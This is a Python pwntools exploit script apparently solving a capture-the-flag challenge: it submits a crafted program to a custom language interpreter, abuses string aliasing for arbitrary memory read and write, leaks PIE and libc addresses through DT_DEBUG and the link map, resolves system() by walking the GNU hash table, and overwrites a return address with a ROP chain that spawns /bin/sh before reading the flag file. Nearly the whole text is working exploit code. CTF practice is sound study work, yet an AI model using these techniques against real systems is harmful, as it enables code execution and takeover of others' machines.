#!/usr/bin/env python3

from pwn import *
import re
import sys

context.terminal = ["foot", "-e", "sh", "-c"]

exe = ELF("./chall_release", checksec=False)
context.binary = exe
context.arch = "amd64"

info = log.info
s    = lambda data, proc=None, **kw: (proc or p).send(data, **kw)
sa   = lambda delim, data=b"", proc=None, **kw: (proc or p).sendafter(delim, data, **kw)
sl   = lambda data=b"", proc=None, **kw: (proc or p).sendline(data, **kw)
sla  = lambda delim, data=b"", proc=None, **kw: (proc or p).sendlineafter(delim, data, **kw)
sn   = lambda num, proc=None, **kw: (proc or p).send(str(num).encode(), **kw)
sna  = lambda delim, num, proc=None, **kw: (proc or p).sendafter(delim, str(num).encode(), **kw)
sln  = lambda num, proc=None, **kw: (proc or p).sendline(str(num).encode(), **kw)
slna = lambda delim, num, proc=None, **kw: (proc or p).sendlineafter(delim, str(num).encode(), **kw)
ru   = lambda delim, proc=None, **kw: (proc or p).recvuntil(delim, **kw)
rl   = lambda proc=None, **kw: (proc or p).recvline(**kw)
r    = lambda numb=4096, proc=None, **kw: (proc or p).recv(numb, **kw)

DT_DEBUG_OFF = 0xfbaf8
RETURN_SITE = 0x3c884
RET_OFF = 0x1401a
POP_RDI_OFF = 0x2218e

# Pack the static PIE-relative part with pwntools. The interpreter adds its
# runtime PIE base and resolves system() before writing the final chain.
ROP_LAYOUT = flat(p64(RET_OFF), p64(POP_RDI_OFF), p64(0), p64(0))
ROP_RET = u64(ROP_LAYOUT[0:8])
ROP_POP_RDI = u64(ROP_LAYOUT[8:16])
SHELL = p64(u64(flat(b"/bin/sh\x00")))
SHELL_WRITES = "\n".join(
    f"z=wb(d+{i},{byte});" for i, byte in enumerate(SHELL)
)

PROGRAM_TEMPLATE = r"""
string s="AAAAAAAA";
string t="BBBBBBBB";
string c="CCCCCCCC";
int n=0;
int o=0;
int v=0;
int b=0;
int h=0;
int d=0;
int p=0;
int z=0;
int ix(){ if(n==0){ n=1; return 0; } return o; }
int rm(){ s=t; c=t; return v; }
int am(){ s=t; h=b; return v; }
int ub(int x){ int y=c[x]; if(y<0){ return y+256; } return y; }
int rr(int x){ return ub(x)+(ub(x+1)<<8)+(ub(x+2)<<16)+(ub(x+3)<<24)+(ub(x+4)<<32)+(ub(x+5)<<40)+(ub(x+6)<<48)+(ub(x+7)<<56); }
int wb(int a,int x){ b=a; v=x; o=0; n=0; s[ix()]=am(); return 0; }
int wq(int a,int x){ z=wb(a,x&255); z=wb(a+1,(x>>8)&255); z=wb(a+2,(x>>16)&255); z=wb(a+3,(x>>24)&255); z=wb(a+4,(x>>32)&255); z=wb(a+5,(x>>40)&255); z=wb(a+6,(x>>48)&255); z=wb(a+7,(x>>56)&255); return 0; }
int pt(int a){ z=wq(d-16,a); z=wq(d-8,65535); return 0; }
int rq(int a){ z=pt(a); return ub(0)+(ub(1)<<8)+(ub(2)<<16)+(ub(3)<<24)+(ub(4)<<32)+(ub(5)<<40)+(ub(6)<<48)+(ub(7)<<56); }
int rd(int a){ z=pt(a); return ub(0)+(ub(1)<<8)+(ub(2)<<16)+(ub(3)<<24); }
int dy(int a,int g){ int x=0; while(1){ x=rq(a); if(x==0){ return 0; } if(x==g){ return rq(a+8); } a=a+16; } return 0; }
int ml(int a){ int i=0; while(i<120){ z=pt(a+i); if(c[0]==108 && c[1]==105 && c[2]==98 && c[3]==99 && c[4]==46 && c[5]==115 && c[6]==111 && c[7]==46 && c[8]==54){ return 1; } if(c[0]==0){ return 0; } i=i+1; } return 0; }
int fl(int m){ while(m!=0){ if(ml(rq(m+8))==1){ return m; } m=rq(m+24); } return 0; }
int mt(int a,int y){ z=pt(a); if(y==1){ if(c[0]==115 && c[1]==121 && c[2]==115 && c[3]==116 && c[4]==101 && c[5]==109 && c[6]==0){ return 1; } } if(y==2){ if(c[0]==101 && c[1]==110 && c[2]==118 && c[3]==105 && c[4]==114 && c[5]==111 && c[6]==110 && c[7]==0){ return 1; } } return 0; }
int gs(int lb,int ld,int y){ int g=dy(ld,1879047925); int nb=rd(g); int so=rd(g+4); int bs=rd(g+8); int st=dy(ld,5); int sy=dy(ld,6); int hs=485418122; if(y==2){ hs=1805901222; } int bk=g+16+bs*8; int bi=hs-(hs/nb)*nb; int i=rd(bk+bi*4); if(i<so){ return 0; } int ch=bk+nb*4+(i-so)*4; int hv=0; int na=0; while(1){ hv=rd(ch); if((hv|1)==(hs|1)){ na=st+rd(sy+i*24); if(mt(na,y)==1){ return lb+rq(sy+i*24+8); } } if((hv&1)!=0){ return 0; } i=i+1; ch=ch+4; } return 0; }
int sr(int e,int r){ int a=e-8; while(a>e-65536){ if(rq(a)==r){ return a; } a=a-8; } return 0; }
int pwn(){
    o=-8; v=200; n=0; s[ix()]=rm();
    d=rr(144)-160; p=rr(88)-1011136;
    int rg=rq(p+__DT_DEBUG_OFF__);
    int lm=fl(rq(rg+8));
    int lb=rq(lm);
    int ld=rq(lm+16);
    int sy=gs(lb,ld,1);
    int en=gs(lb,ld,2);
    int ev=rq(en);
    int ra=sr(ev,p+__RETURN_SITE__);
    __SHELL_WRITES__
    z=wq(ra,p+__ROP_RET__);
    z=wq(ra+8,p+__ROP_POP_RDI__);
    z=wq(ra+16,d);
    z=wq(ra+24,sy);
    return 0;
}
pwn();
__EOF__
"""


def build_program():
    program = PROGRAM_TEMPLATE
    values = {
        "__DT_DEBUG_OFF__": DT_DEBUG_OFF,
        "__RETURN_SITE__": RETURN_SITE,
        "__ROP_RET__": ROP_RET,
        "__ROP_POP_RDI__": ROP_POP_RDI,
        "__SHELL_WRITES__": SHELL_WRITES,
    }
    for key, value in values.items():
        program = program.replace(key, str(value))
    return program


PROGRAM = build_program()
PROMPT = b"Send your program (end with __EOF__):"
FLAG_RE = re.compile(rb"[A-Za-z0-9_-]+\{[^}\r\n]{1,200}\}")


def GDB():
    if not args.REMOTE and args.GDB:
        gdb.attach(p, gdbscript="c")
        sleep(1)


def run_tube():
    output = ru(PROMPT, timeout=10)
    info("sending exploit program")
    sl(PROGRAM.encode())
    output += p.recvrepeat(timeout=2)
    if p.poll() is not None:
        return output
    sl(b"cat /home/ctf/flag.txt 2>/dev/null || cat flag.txt; exit")
    output += p.recvall(timeout=5)
    return output


def main():
    global p
    if args.REMOTE:
        p = remote(args.HOST or "127.0.0.1", int(args.PORT or 5000), timeout=10)
    else:
        p = process(["/lib64/ld-linux-x86-64.so.2", exe.path], cwd=exe.path.rsplit("/", 1)[0])
        p.settimeout(10)
    GDB()
    output = run_tube()
    p.close()
    sys.stdout.buffer.write(output)
    if not FLAG_RE.search(output):
        raise SystemExit("no flag-like output; inspect the exploit output and target build")


if __name__ == "__main__":
    main()
